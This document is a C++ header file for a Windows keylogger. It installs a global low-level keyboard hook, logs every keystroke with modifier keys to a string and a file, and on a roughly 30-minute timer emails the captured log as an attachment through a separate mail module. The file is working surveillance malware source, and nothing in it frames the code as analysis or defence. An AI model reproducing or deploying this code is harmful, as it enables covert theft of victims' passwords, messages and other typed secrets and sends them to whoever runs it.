#ifndef KEYBHOOK_H
#define KEYBHOOK_H

#include <cstdio>
#include <fstream>
#include <iostream>
#include <string>
#include "windows.h"
#include "IO.h"
#include "Helper.h"
#include "KeyConstants.h"
#include "Timer.h"
#include "SendMail.h"

inline std::string KeyLog = "";
inline HHOOK eHOOK = NULL;

inline void TimerSendMail()
{
    if (KeyLog.empty())
        return;

    std::string last_file = IO::WriteLog(KeyLog);

    if (last_file.empty())
    {
        Helper::WriteAppLog("File creation was not successful. KeyLog '" + KeyLog + "'");
        return;
    }

    std::string full_path = IO::GetOurPath(true) + last_file;

    int x = Mail::SendMail(
        "Log [" + last_file + "]",
        "Hi :)\nThe file has been attached to this mail :)\nFor testing, enjoy:\n" + KeyLog,
        full_path
    );

    if (x != 7)
    {
        Helper::WriteAppLog("Mail was not sent! Error code: " + Helper::ToString(x));
        std::remove(full_path.c_str());
    }
    else
    {
        KeyLog.clear();
    }
}

inline Timer MailTimer(TimerSendMail, 500 * 60, Timer::Infinite);

inline LRESULT CALLBACK OurKeyboardProc(int nCode, WPARAM wparam, LPARAM lparam)
{
    if (nCode < 0 || lparam == 0)
        return CallNextHookEx(eHOOK, nCode, wparam, lparam);

    const KBDLLHOOKSTRUCT *kbs = reinterpret_cast<const KBDLLHOOKSTRUCT *>(lparam);
    constexpr size_t kNumKeys = sizeof(Keys::KEYS) / sizeof(Keys::KEYS[0]);

    if (kbs->vkCode >= kNumKeys)
        return CallNextHookEx(eHOOK, nCode, wparam, lparam);

    if (wparam == WM_KEYDOWN || wparam == WM_SYSKEYDOWN)
    {
        KeyLog += Keys::KEYS[kbs->vkCode].Name;
        if (kbs->vkCode == VK_RETURN)
            KeyLog += '\n';
    }
    else if (wparam == WM_KEYUP || wparam == WM_SYSKEYUP)
    {
        const DWORD key = kbs->vkCode;
        if (key == VK_CONTROL || key == VK_LCONTROL || key == VK_RCONTROL ||
            key == VK_SHIFT || key == VK_RSHIFT || key == VK_LSHIFT ||
            key == VK_MENU || key == VK_LMENU || key == VK_RMENU ||
            key == VK_CAPITAL || key == VK_NUMLOCK ||
            key == VK_LWIN || key == VK_RWIN)
        {
            std::string KeyName = Keys::KEYS[kbs->vkCode].Name;
            if (KeyName.size() > 1)
            {
                KeyName.insert(1, "/");
                KeyLog += KeyName;
            }
        }
    }

    return CallNextHookEx(eHOOK, nCode, wparam, lparam);
}

inline bool InstallHook()
{
    Helper::WriteAppLog("Hook Started... Timer started");
    MailTimer.Start(true);

    eHOOK = SetWindowsHookEx(WH_KEYBOARD_LL, OurKeyboardProc, GetModuleHandle(NULL), 0);

    return eHOOK != NULL;
}

inline bool UninstallHook()
{
    if (eHOOK == NULL)
        return true;

    const BOOL b = UnhookWindowsHookEx(eHOOK);
    eHOOK = NULL;
    return static_cast<bool>(b);
}

inline bool isHooked()
{
    return eHOOK != NULL;
}

#endif // KEYBHOOK_H
